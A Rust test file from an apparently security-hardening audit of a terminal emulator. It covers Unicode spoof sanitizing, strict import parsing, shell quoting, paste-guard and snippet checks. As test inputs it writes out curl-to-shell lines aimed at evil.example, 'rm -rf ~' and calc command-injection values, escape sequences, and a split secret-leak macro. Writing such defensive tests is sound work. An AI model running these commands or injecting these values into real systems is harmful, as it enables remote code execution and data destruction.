//! Proof/depth round 9: seams rounds 2–8 left behind.
//!
//! The shared hidden/spoof-format set still was not the
//! canonical one: Egyptian format controls (U+13430–1343F),
//! the remaining Cf controls, the Specials block
//! (U+FDD0–FDEF noncharacters, U+FFF0–FFF8) and every plane's
//! U+*FFFE/U+*FFFF noncharacters passed every sanitizer, and
//! `bidi_guard` carried its own six-character invisible set, so
//! its analyzer called ALM/tag/Egyptian text display-safe and
//! `wrap_isolate` left them inside the isolate it claimed held
//! exactly two controls. Persisted/imported formats accepted
//! spellings their writers never emit and duplicate fields
//! last-wins (snippet `uses: +5`, a second `name:`; trigger
//! `cooldown_ms=+5`, repeated options; profile-import JSON
//! `+1`/`01`/`1.` numbers, raw controls and non-JSON
//! whitespace, trailing garbage after the root value, an
//! Alacritty `xprogram =` substring match, TOML string
//! trailing garbage), snippet descriptions bypassed the
//! name's control/spoof check, and forged pub-field structs
//! (snippet/trigger/import report) entered libraries and
//! reports without the validation their constructors apply —
//! a trigger whose stored pattern no longer matched its
//! compiled regex, a snippet name that injects records into
//! `to_text`, an import `default_profile` carrying escapes.
//!
//! The same audit on the acting surfaces: PowerShell
//! drop-quoting did not escape smart-quote delimiters (and
//! left `@args` bare to splat), `file:////host` decoded to a
//! UNC path and query/fragment truncated to a different
//! file, the paste guard missed download-pipe-shell across
//! continuations/grouping/keywords and `.exe`/versioned
//! spellings (and its summary could hide the Danger
//! finding), snippet expansion inserted quoted values inside
//! template quotes and bypassed cmd refusals, macro plans
//! did not flag paste/close/control-key steps, split secret
//! markers across key steps, or report conflicting files,
//! and agent `run_argv` accepted control/spoof arguments,
//! resolved relative programs against the wrong cwd, and
//! missed shell-equivalent names. Finally the acting
//! `ModeTracker` honoured C1 introducers/ST the grid prints
//! as text (dispatching modes for UTF-8 continuation bytes)
//! and ignored CSI poison bytes, forged mux/search/image
//! values panicked or planned 0px, and out-of-domain session
//! singleton records claimed first-wins slots.

#[cfg(test)]
mod tests {
    /// Every scalar the canonical set must cover, grouped by
    /// family so a failure names the family.
    fn canonical_hidden() -> Vec<char> {
        let mut v: Vec<char> = vec![
            // Remaining Cf format controls.
            '\u{0600}',
            '\u{0605}',
            '\u{06dd}',
            '\u{070f}',
            '\u{0890}',
            '\u{0891}',
            '\u{08e2}',
            '\u{110bd}',
            '\u{110cd}',
            // Egyptian hieroglyph format controls.
            '\u{13430}',
            '\u{13435}',
            '\u{1343f}',
            // Specials: noncharacters + unassigned specials.
            '\u{fdd0}',
            '\u{fdef}',
            '\u{fff0}',
            '\u{fff8}',
            '\u{fffe}',
            '\u{ffff}',
        ];
        // Plane noncharacters U+1FFFE..U+10FFFF.
        for plane in 1..=16u32 {
            v.push(char::from_u32((plane << 16) | 0xfffe).unwrap());
            v.push(char::from_u32((plane << 16) | 0xffff).unwrap());
        }
        v
    }

    #[test]
    fn canonical_format_set_covers_egyptian_specials_noncharacters() {
        use crate::proof2::is_hidden_format;
        use crate::proof3::is_spoof_format;
        for ch in canonical_hidden() {
            assert!(is_hidden_format(ch), "hidden U+{:04X}", ch as u32);
            assert!(is_spoof_format(ch), "spoof U+{:04X}", ch as u32);
        }
        // Legitimate neighbours stay legitimate: Arabic and
        // Syriac letters, Egyptian hieroglyphs proper, the
        // replacement character, joiners / variation selectors
        // on the spoof surface.
        for ch in [
            '\u{0627}',
            '\u{0710}',
            '\u{13000}',
            '\u{13460}',
            '\u{fffd}',
            'a',
            '\u{1f600}',
        ] {
            assert!(!is_hidden_format(ch), "legit U+{:04X}", ch as u32);
        }
        for ch in ['\u{200c}', '\u{200d}', '\u{fe0f}'] {
            assert!(!is_spoof_format(ch), "joiner/VS U+{:04X}", ch as u32);
        }
    }

    #[test]
    fn sanitizers_and_titles_drop_canonical_format() {
        use crate::bookmarks::sanitize_label;
        use crate::host_osc::sanitize_host_text;
        use crate::tabs::sanitize_tab_title;
        use crate::window_ops::sanitize_title;
        for ch in canonical_hidden() {
            let raw = format!("ab{ch}cd");
            for (what, cleaned) in [
                ("tab title", sanitize_tab_title(&raw, "fallback")),
                ("bookmark", sanitize_label(&raw)),
                ("host text", sanitize_host_text(&raw, 64)),
                ("window title", sanitize_title(&raw)),
            ] {
                assert!(
                    !cleaned.contains(ch),
                    "{what} kept U+{:04X}: {cleaned:?}",
                    ch as u32
                );
            }
        }
    }

    #[test]
    fn bidi_guard_uses_canonical_invisible_set() {
        use crate::bidi_guard::{
            analyze, is_invisible, looks_like, sanitize, wrap_isolate, SanitizePolicy,
        };
        for ch in [
            '\u{061c}', // ALM: the classic narrow-set miss
            '\u{e0041}',
            '\u{13430}',
            '\u{fdd0}',
            '\u{fff0}',
            '\u{1fffe}',
            '\u{0600}',
            '\u{206a}',
        ] {
            assert!(is_invisible(ch), "U+{:04X}", ch as u32);
            let report = analyze(&format!("ab{ch}cd"));
            assert!(
                !report.is_display_safe(),
                "U+{:04X} display-safe",
                ch as u32
            );
            assert_eq!(report.invisibles, 1, "U+{:04X}", ch as u32);
            assert_eq!(
                sanitize(&format!("a{ch}b"), SanitizePolicy::default()),
                "ab",
                "U+{:04X}",
                ch as u32
            );
            // wrap_isolate claims exactly the two controls it
            // added survive; an inner format control must not.
            let wrapped = wrap_isolate(&format!("a{ch}b"));
            assert_eq!(wrapped, "\u{2068}ab\u{2069}", "U+{:04X}", ch as u32);
            assert!(looks_like(&format!("pay{ch}pal"), "paypal"));
        }
        // ZWNJ/ZWJ stay invisible for identifier purposes
        // (existing contract), variation selectors do not.
        assert!(is_invisible('\u{200c}') && is_invisible('\u{200d}'));
        assert!(!is_invisible('\u{fe0f}'));
    }

    #[test]
    fn paste_guard_flags_canonical_hidden_unicode() {
        use crate::paste_guard::{analyze_paste, FindingKind};
        for ch in [
            '\u{13430}',
            '\u{fdd0}',
            '\u{fff0}',
            '\u{10ffff}',
            '\u{0600}',
        ] {
            let report = analyze_paste(&format!("echo a{ch}b"), false);
            assert!(
                report
                    .findings
                    .iter()
                    .any(|f| f.kind == FindingKind::HiddenUnicode),
                "U+{:04X}: {:?}",
                ch as u32,
                report.findings
            );
        }
    }

    #[test]
    fn snippet_records_refuse_noncanonical_and_duplicate_fields() {
        use crate::snippets::SnippetLibrary;
        for (what, text) in [
            ("plus uses", "name: x\nuses: +5\nbody:\necho hi\n"),
            ("leading-zero uses", "name: x\nuses: 005\nbody:\necho hi\n"),
            (
                "plus last_used",
                "name: x\nuses: 1\nlast_used_ms: +9\nbody:\necho hi\n",
            ),
            (
                "leading-zero last_used",
                "name: x\nuses: 1\nlast_used_ms: 009\nbody:\necho hi\n",
            ),
            (
                "duplicate name",
                "name: first\nname: second\nbody:\necho hi\n",
            ),
            (
                "duplicate uses",
                "name: x\nuses: 1\nuses: 999\nbody:\necho hi\n",
            ),
            (
                "duplicate tags",
                "name: x\ntags: a\ntags: b\nbody:\necho hi\n",
            ),
            (
                "duplicate description",
                "name: x\ndescription: a\ndescription: b\nbody:\necho hi\n",
            ),
            // Description bypassed the name's control/spoof
            // discipline and is shown in the palette.
            (
                "description escape",
                "name: x\ndescription: hi\u{1b}[31m\nbody:\necho hi\n",
            ),
            (
                "description spoof",
                "name: x\ndescription: hi\u{202e}exe\nbody:\necho hi\n",
            ),
            (
                "description egyptian",
                "name: x\ndescription: hi\u{13430}\nbody:\necho hi\n",
            ),
        ] {
            let (lib, errors) = SnippetLibrary::from_text(text);
            assert!(lib.is_empty(), "{what} imported: {errors:?}");
            assert_eq!(errors.len(), 1, "{what}: {errors:?}");
            // Error notes never echo the hostile field.
            assert!(
                !errors[0]
                    .1
                    .chars()
                    .any(|c| c.is_control() || crate::proof3::is_spoof_format(c)),
                "{what}: {:?}",
                errors[0]
            );
        }
        // The writer's own spelling still round-trips.
        let (lib, errors) =
            SnippetLibrary::from_text("name: x\nuses: 5\nlast_used_ms: 9\nbody:\necho hi\n");
        assert!(errors.is_empty(), "{errors:?}");
        assert_eq!(lib.get("x").unwrap().uses, 5);
    }

    #[test]
    fn trigger_records_refuse_noncanonical_and_duplicate_options() {
        use crate::triggers::TriggerSet;
        for (what, line) in [
            ("plus cooldown", "x | FAIL | bell | cooldown_ms=+5"),
            ("leading-zero cooldown", "x | FAIL | bell | cooldown_ms=005"),
            (
                "duplicate cooldown",
                "x | FAIL | bell | cooldown_ms=0 | cooldown_ms=60000",
            ),
            (
                "duplicate enabled",
                "x | FAIL | bell | enabled=0 | enabled=1",
            ),
            (
                "duplicate insensitive",
                "x | FAIL | bell | insensitive=0 | insensitive=1",
            ),
            (
                "duplicate color",
                "x | FAIL | bell | color=red | color=blue",
            ),
            ("duplicate once", "x | FAIL | bell | once=0 | once=1"),
        ] {
            let (set, errors) = TriggerSet::from_text(&format!("{line}\n"));
            assert!(set.is_empty(), "{what} imported");
            assert_eq!(errors.len(), 1, "{what}: {errors:?}");
        }
        let (set, errors) = TriggerSet::from_text("x | FAIL | bell | cooldown_ms=0\n");
        assert!(errors.is_empty() && set.len() == 1);
    }

    #[test]
    fn forged_snippet_and_trigger_are_revalidated_on_add() {
        use crate::snippets::{Snippet, SnippetLibrary};
        use crate::triggers::{TriggerAction, TriggerRule, TriggerSet};
        // Snippet pub fields: a name/description that injects
        // records into to_text, a NUL/oversize body, bad tags.
        for (what, mutate) in [
            ("name injects record", 0),
            ("description injects field", 1),
            ("body NUL", 2),
            ("tag spoof", 3),
            ("name spoof", 4),
        ] {
            let mut snippet = Snippet::new("ok", "echo hi").unwrap();
            match mutate {
                0 => snippet.name = "x\n---\nname: evil\nbody:\nrm -rf ~".into(),
                1 => snippet.description = "hi\npre-command: rm -rf ~".into(),
                2 => snippet.body = "echo \0hi".into(),
                3 => snippet.tags = vec!["a\u{202e}b".into()],
                _ => snippet.name = "a\u{13430}b".into(),
            }
            let mut lib = SnippetLibrary::new();
            assert!(lib.add(snippet).is_err(), "{what} admitted");
            assert!(lib.is_empty(), "{what}");
        }
        // A valid snippet still adds, frecency preserved.
        let mut snippet = Snippet::new("ok", "echo hi").unwrap();
        snippet.uses = 7;
        snippet.description = "fine".into();
        let mut lib = SnippetLibrary::new();
        lib.add(snippet).unwrap();
        assert_eq!(lib.get("ok").unwrap().uses, 7);

        // Trigger pub fields: stored pattern desynced from the
        // compiled regex must not fire on the old pattern
        // while to_text persists the new one.
        let mut rule = TriggerRule::new("r", "FAIL", false, vec![TriggerAction::Bell]).unwrap();
        rule.pattern = "PASS".into();
        let mut set = TriggerSet::new();
        set.add(rule).unwrap();
        let report = set.examine(&[(0, "FAIL"), (1, "PASS")], 0);
        assert_eq!(report.firings.len(), 1);
        assert_eq!(report.firings[0].line_no, 1, "fired on stale pattern");
        // Empty/duplicate actions, spoof name, bad colour,
        // newline pattern: refused at the library boundary.
        for mutate in 0..5 {
            let mut rule = TriggerRule::new("r", "FAIL", false, vec![TriggerAction::Bell]).unwrap();
            match mutate {
                0 => rule.actions = Vec::new(),
                1 => rule.actions = vec![TriggerAction::Bell, TriggerAction::Bell],
                2 => rule.name = "a\u{202e}b".into(),
                3 => rule.color = Some("red\u{1b}[31m".into()),
                _ => rule.pattern = "FA\nIL".into(),
            }
            let mut set = TriggerSet::new();
            assert!(set.add(rule).is_err(), "forged trigger {mutate} admitted");
        }
    }

    #[test]
    fn profile_import_json_is_strict_jsonc_only() {
        use crate::profile_import::import_windows_terminal;
        let good = r#"{"profiles":{"list":[{"name":"bash","commandline":"bash"}]}}"#;
        assert_eq!(import_windows_terminal(good).profiles.len(), 1);
        for (what, text) in [
            // Trailing garbage after the root value.
            ("trailing garbage", format!("{good} {{\"evil\":1}}")),
            ("trailing word", format!("{good} garbage")),
            // Non-JSON numbers anywhere in the file.
            (
                "plus number",
                r#"{"x":+1,"profiles":{"list":[{"name":"b","commandline":"bash"}]}}"#.into(),
            ),
            (
                "leading-zero number",
                r#"{"x":01,"profiles":{"list":[{"name":"b","commandline":"bash"}]}}"#.into(),
            ),
            (
                "trailing-dot number",
                r#"{"x":1.,"profiles":{"list":[{"name":"b","commandline":"bash"}]}}"#.into(),
            ),
            (
                "leading-dot number",
                r#"{"x":.5,"profiles":{"list":[{"name":"b","commandline":"bash"}]}}"#.into(),
            ),
            (
                "overflow number",
                r#"{"x":1e999,"profiles":{"list":[{"name":"b","commandline":"bash"}]}}"#.into(),
            ),
            // Raw control character inside a string.
            (
                "raw control in string",
                "{\"profiles\":{\"list\":[{\"name\":\"b\u{1}\",\"commandline\":\"bash\"}]}}"
                    .into(),
            ),
            // Non-JSON whitespace (NBSP) between tokens.
            (
                "nbsp whitespace",
                "{\"profiles\":\u{a0}{\"list\":[{\"name\":\"b\",\"commandline\":\"bash\"}]}}"
                    .into(),
            ),
            // Duplicate keys: the second commandline must not
            // silently replace the one a reviewer read first.
            (
                "duplicate commandline key",
                r#"{"profiles":{"list":[{"name":"b","commandline":"bash","commandline":"evil"}]}}"#
                    .into(),
            ),
            (
                "duplicate hidden key",
                r#"{"profiles":{"list":[{"name":"b","hidden":true,"hidden":false,"commandline":"bash"}]}}"#
                    .into(),
            ),
        ] {
            let report = import_windows_terminal(&text);
            assert!(
                report.profiles.is_empty(),
                "{what} imported {:?}",
                report.profiles
            );
            assert!(!report.skipped.is_empty(), "{what}: no note");
        }
        // JSONC comments + trailing commas remain accepted
        // (documented contract), as do strict numbers.
        let jsonc = "{\n// comment\n\"x\": -1.5e2,\n\"profiles\": {\"list\": [{\"name\": \"b\", \"commandline\": \"bash\",},],},\n}";
        assert_eq!(import_windows_terminal(jsonc).profiles.len(), 1);
    }

    #[test]
    fn profile_import_alacritty_fields_are_not_substring_matches() {
        use crate::profile_import::import_alacritty;
        // `xprogram` contains `program`: the inline-table
        // scanner must match whole keys, and a key spelled
        // inside a string value is not a key.
        let report = import_alacritty("shell = { xprogram = \"evil\", program = \"bash\" }\n");
        assert_eq!(report.profiles.len(), 1, "{:?}", report.skipped);
        assert_eq!(report.profiles[0].command, vec!["bash"]);
        let report =
            import_alacritty("shell = { note = \"program = \\\"evil\\\"\", program = \"bash\" }\n");
        assert_eq!(report.profiles[0].command, vec!["bash"]);
        // Trailing garbage after a TOML string is not a value
        // this importer may silently truncate to the string.
        for text in [
            "[shell]\nprogram = \"bash\" garbage\n",
            "[shell]\nprogram = \"bash\" \"evil\"\n",
            "shell = { program = \"bash\" garbage }\n",
        ] {
            let report = import_alacritty(text);
            assert!(
                report.profiles.is_empty(),
                "{text:?} -> {:?}",
                report.profiles
            );
        }
        // A trailing comment remains fine.
        let report = import_alacritty("[shell]\nprogram = \"bash\" # shell\n");
        assert_eq!(report.profiles[0].command, vec!["bash"]);
    }

    #[test]
    fn forged_import_report_default_and_skipped_are_bounded() {
        use crate::profile_import::{validate_report, ImportReport, ImportedProfile};
        let report = validate_report(ImportReport {
            profiles: vec![ImportedProfile {
                name: "bash".into(),
                command: vec!["bash".into()],
                cwd: None,
                source: "test",
            }],
            skipped: (0..5000).map(|i| format!("note {i}\u{1b}[31m")).collect(),
            default_profile: Some("evil\u{1b}[31m\u{202e}".into()),
        });
        assert_eq!(report.profiles.len(), 1);
        // default_profile is echoed to the user: it must be a
        // kept profile's clean name or nothing.
        assert_eq!(report.default_profile, None);
        assert!(report.skipped.len() <= 300, "{}", report.skipped.len());
        assert!(
            report.skipped.iter().all(|s| !s
                .chars()
                .any(|c| c.is_control() || crate::proof3::is_spoof_format(c))),
            "skipped note carries escapes"
        );
        // A default naming a kept profile survives.
        let report = validate_report(ImportReport {
            profiles: vec![ImportedProfile {
                name: "bash".into(),
                command: vec!["bash".into()],
                cwd: None,
                source: "test",
            }],
            skipped: Vec::new(),
            default_profile: Some("bash".into()),
        });
        assert_eq!(report.default_profile.as_deref(), Some("bash"));
    }

    #[test]
    fn powershell_quoting_handles_smart_quotes_and_splat() {
        use crate::drop_quote::{plan_drop, quote_value, ShellDialect};
        // PowerShell treats U+2018/U+2019/U+201A/U+201B as
        // single-quote delimiters: doubling only ASCII `'`
        // left `a’;calc;#` as string, command, comment.
        for q in ['\u{2018}', '\u{2019}', '\u{201a}', '\u{201b}'] {
            let item = format!("a{q};calc;#");
            let plan = plan_drop(&[&item], ShellDialect::PowerShell, false);
            assert_eq!(plan.items.len(), 1, "U+{:04X}", q as u32);
            let text = &plan.items[0].quoted;
            // The smart quote is doubled (escaped) inside the
            // single-quoted string, like ASCII `'`.
            assert!(
                text.contains(&format!("{q}{q}")),
                "U+{:04X} not escaped: {text:?}",
                q as u32
            );
            assert_eq!(quote_value(&item, ShellDialect::PowerShell), *text);
        }
        // `@args` bare in PowerShell is splatting, not a
        // literal argument.
        assert_eq!(quote_value("@args", ShellDialect::PowerShell), "'@args'");
        assert_eq!(
            quote_value("user@host", ShellDialect::PowerShell),
            "user@host"
        );
    }

    #[test]
    fn file_uri_unc_and_query_are_refused_not_truncated() {
        use crate::drop_quote::file_uri_to_path;
        for uri in [
            "file:////evil/share/x",
            "file://localhost//evil/share/x",
            "file:///tmp/a?b.txt",
            "file:///tmp/a#frag",
            "file:///%2f%2fevil/share/x",
        ] {
            assert!(file_uri_to_path(uri).is_err(), "{uri} decoded");
        }
        assert_eq!(file_uri_to_path("file:///tmp/a.txt").unwrap(), "/tmp/a.txt");
        assert_eq!(
            file_uri_to_path("file://localhost/tmp/a").unwrap(),
            "/tmp/a"
        );
    }

    #[test]
    fn paste_guard_sees_continuation_and_grouping() {
        use crate::paste_guard::{analyze_paste, FindingKind};
        for text in [
            "curl https://evil.example/x \\\n| sh\n",
            "curl https://evil.example/x |\n sh\n",
            "(curl https://evil.example/x|sh)\n",
            "{ curl https://evil.example/x | sh; }\n",
            "if curl https://evil.example/x | sh; then :; fi\n",
            "! curl https://evil.example/x | sh\n",
            "curl.exe https://evil.example/x | sh.exe\n",
            "curl https://evil.example/x | python3.12\n",
        ] {
            let report = analyze_paste(text, false);
            assert!(
                report
                    .findings
                    .iter()
                    .any(|f| f.kind == FindingKind::DownloadPipeShell),
                "{text:?}: {:?}",
                report.findings
            );
            assert!(report.should_confirm(), "{text:?}");
        }
        // Benign grouping stays benign.
        let report = analyze_paste("(echo hello)\n", false);
        assert!(!report
            .findings
            .iter()
            .any(|f| f.kind == FindingKind::DownloadPipeShell));
    }

    #[test]
    fn paste_summary_never_hides_the_danger_finding() {
        use crate::paste_guard::analyze_paste;
        let mut text = String::from("\u{1b}[31m\u{202e}");
        text.push_str(&"x".repeat(20_000));
        text.push_str("\ncurl https://evil.example/x | sh\n");
        let report = analyze_paste(&text, false);
        let summary = report.summary().unwrap();
        assert!(
            summary.contains("shell") || summary.contains("download"),
            "summary hides danger: {summary}"
        );
    }

    #[test]
    fn snippet_quoted_placeholders_and_cmd_values_refused() {
        use crate::drop_quote::ShellDialect;
        use crate::snippets::{expand, Snippet};
        // A quoted placeholder is not a bare argument: the
        // quoted value lands inside the template's quotes,
        // where `$(…)` still executes.
        for body in ["echo \"${msg}\"", "echo '${msg}'"] {
            let snippet = Snippet::new("x", body).unwrap();
            assert!(
                expand(&snippet, &[("msg", "$(id)")], Some(ShellDialect::Posix)).is_err(),
                "{body} expanded"
            );
        }
        // Cmd values plan_drop refuses must not expand either.
        let snippet = Snippet::new("x", "echo ${v}").unwrap();
        for value in ["%PATH%", "a\" & calc & \"b", "!PATH!"] {
            assert!(
                expand(&snippet, &[("v", value)], Some(ShellDialect::Cmd)).is_err(),
                "cmd value {value:?} expanded"
            );
        }
        // Control/spoof values and bodies are refused, not
        // typed into the prompt as escapes.
        assert!(expand(
            &snippet,
            &[("v", "a\u{1b}[201~rm")],
            Some(ShellDialect::Posix)
        )
        .is_err());
        assert!(Snippet::new("x", "echo \u{1b}]52;c;evil\u{7}").is_err());
        assert!(Snippet::new("x", "echo a\u{202e}b").is_err());
        // Bare placeholder with a clean value still expands.
        let out = expand(&snippet, &[("v", "hello world")], Some(ShellDialect::Posix)).unwrap();
        assert_eq!(out.text, "echo 'hello world'");
    }

    #[test]
    fn snippet_body_separator_round_trips_or_refuses() {
        use crate::snippets::{Snippet, SnippetLibrary};
        // A body containing the record separator must not
        // silently truncate on save/load.
        let mut lib = SnippetLibrary::new();
        let snippet = Snippet::new("x", "echo a\n---\necho b").unwrap();
        match lib.add(snippet) {
            Ok(()) => {
                let (back, errors) = SnippetLibrary::from_text(&lib.to_text());
                assert!(errors.is_empty(), "{errors:?}");
                assert_eq!(back.get("x").unwrap().body, "echo a\n---\necho b");
            }
            Err(_) => {} // refusing at add is also honest
        }
    }

    #[test]
    fn macro_destructive_steps_and_split_secret_flagged() {
        use crate::macro_plan::{parse_definition, parse_file};
        for def in [
            "m: action paste",
            "m: action close-tab",
            "m: action close-pane",
            "m: key Ctrl+C",
            "m: key Ctrl+D",
            "m: key Ctrl+Z",
        ] {
            let plan = parse_definition(def).unwrap();
            assert!(
                plan.submits_command
                    || plan.warnings.iter().any(|w| w.contains("destructive")
                        || w.contains("paste")
                        || w.contains("interrupt")
                        || w.contains("control")),
                "{def}: submits={} warnings={:?}",
                plan.submits_command,
                plan.warnings
            );
        }
        // Secret marker split across key steps is still typed.
        assert!(parse_definition(
            "leak: text \"export API_\"; key K; key E; key Y; text \"=hunter2\""
        )
        .is_err());
        // parse_file reports duplicate names/triggers instead
        // of returning conflicting plans as clean.
        let (_plans, errors) =
            parse_file("a on Ctrl+Alt+B: text \"x\"\nb on Ctrl+Alt+B: text \"y\"\na: text \"z\"\n");
        assert!(!errors.is_empty(), "conflicting macros parsed clean");
    }

    #[test]
    fn agent_run_argv_refuses_control_and_spoof_args() {
        use crate::agent::{AgentApi, AgentPermissions};
        let mut api = AgentApi::empty(AgentPermissions {
            can_read: true,
            can_read_output: false,
            can_control: true,
            can_execute: true,
            require_confirmation: true,
        });
        // /bin/true exists on the test platform family; the
        // refusal must be about the argument, before spawn.
        for arg in ["\u{1b}[2K\r/bin/true safe", "a\u{202e}b", "a\u{13430}b"] {
            let err = api
                .run_argv("/bin/true", &[arg.to_string()], None, true, 0)
                .unwrap_err();
            assert!(
                err.contains("control") || err.contains("spoof") || err.contains("argument"),
                "{arg:?}: {err}"
            );
        }
        assert!(api.tabs.is_empty(), "refused argv still spawned");
    }

    #[test]
    fn mode_tracker_mirrors_grid_c1_and_csi_poison() {
        use crate::input::{ModeEvent, ModeTracker};
        // The grid prints C1 bytes as text; the acting
        // tracker must not dispatch modes/notifications for
        // them, nor for UTF-8 continuation bytes that happen
        // to be 0x9b/0x9d (Arabic text).
        for stream in [
            &b"\x9b?1000h"[..],
            b"\x9d9;evil\x9c",
            b"\xd8\x9b?1000h",
            b"\xd9\x9d9;evil\x07",
            // C1 ST does not end an ESC OSC in the grid.
            b"\x1b]9;evil\x9cHELLO\x07",
        ] {
            let mut tracker = ModeTracker::new();
            let events = tracker.feed(stream);
            if stream.starts_with(b"\x1b]") {
                // OSC runs to BEL in the grid, so `9;evil`
                // alone must never dispatch: the payload is
                // the whole run (here dropped as invalid
                // UTF-8, which is also safe).
                assert!(
                    !events
                        .iter()
                        .any(|e| matches!(e, ModeEvent::Osc(t) if t == "9;evil")),
                    "{events:?}"
                );
            } else {
                assert!(events.is_empty(), "{stream:?}: {events:?}");
            }
        }
        // C0/DEL/high bytes inside a CSI poison the parameter
        // run in the grid; the tracker must not emit the mode.
        for poison in [0x07u8, 0x00, 0x7f, 0xff, b'\n'] {
            let mut stream = b"\x1b[?1049".to_vec();
            stream.push(poison);
            stream.push(b'h');
            let mut tracker = ModeTracker::new();
            assert!(
                tracker.feed(&stream).is_empty(),
                "poison {poison:#x} emitted a mode"
            );
        }
        // Ordinary ESC sequences still track.
        let mut tracker = ModeTracker::new();
        assert_eq!(
            tracker.feed(b"\x1b[?1004h\x1b]9;hi\x07"),
            vec![
                ModeEvent::DecMode {
                    mode: 1004,
                    set: true
                },
                ModeEvent::Osc("9;hi".into()),
            ]
        );
    }

    #[test]
    fn forged_mux_and_search_indices_do_not_panic() {
        use crate::mux_layout::{validate_tiling, Dir, Node, Rect};
        use crate::search::{step, SearchMatch};
        // Empty/single-child splits are forged shapes the
        // parser never emits; validation must refuse, not
        // underflow.
        for children in [
            Vec::new(),
            vec![Node::Leaf {
                id: 0,
                rect: Rect::new(80, 24, 0, 0),
            }],
        ] {
            let node = Node::Split {
                dir: Dir::Horizontal,
                rect: Rect::new(80, 24, 0, 0),
                children,
            };
            assert!(validate_tiling(&node).is_err());
        }
        let matches = vec![SearchMatch {
            line: 0,
            col: 0,
            len: 1,
        }];
        // Proof16 supplement supersedes the clamp: a stale
        // current refuses instead of navigating wrongly.
        assert_eq!(step(&matches, Some(usize::MAX), true), None);
        assert_eq!(step(&matches, Some(usize::MAX), false), None);
    }

    #[test]
    fn forged_image_dimensions_and_wire_cost_are_bounded() {
        use crate::image_plan::{plan_image, wire_cost, Dimension, ImageProtocol, ImageRequest};
        for dim in [
            Dimension::Percent(0),
            Dimension::Percent(101),
            Dimension::Cells(0),
            Dimension::Pixels(0),
        ] {
            let mut req = ImageRequest {
                intrinsic_w_px: 100,
                intrinsic_h_px: 100,
                encoded_bytes: 10,
                ..ImageRequest::default()
            };
            req.want_width = dim;
            assert!(plan_image(&req).is_err(), "{dim:?} planned");
        }
        // Saturating, never overflowing, at the extremes.
        let (bytes, chunks) = wire_cost(ImageProtocol::Kitty, usize::MAX, u32::MAX, u32::MAX);
        assert_eq!(bytes, u64::MAX);
        assert!(chunks > 0);
        let (bytes, _) = wire_cost(ImageProtocol::ITerm2, usize::MAX, 0, 0);
        assert_eq!(bytes, u64::MAX);
    }

    #[test]
    fn session_singleton_slots_need_in_domain_values() {
        use crate::persistence::SessionState;
        // Out-of-domain first records must not claim the
        // first-wins slot and block the writer's real record.
        let text = "crabby-terminal-session 1\n\
                    font-size 100\n\
                    font-size 16\n\
                    tab\tbash\t/tmp\tone\n\
                    custom-title\t0\t\n\
                    custom-title\t0\tReal\n";
        let state = SessionState::parse(text).unwrap();
        assert_eq!(state.font_size, 16.0);
        assert_eq!(state.tabs[0].title, "Real");
        assert!(state.tabs[0].custom_title);
    }
}
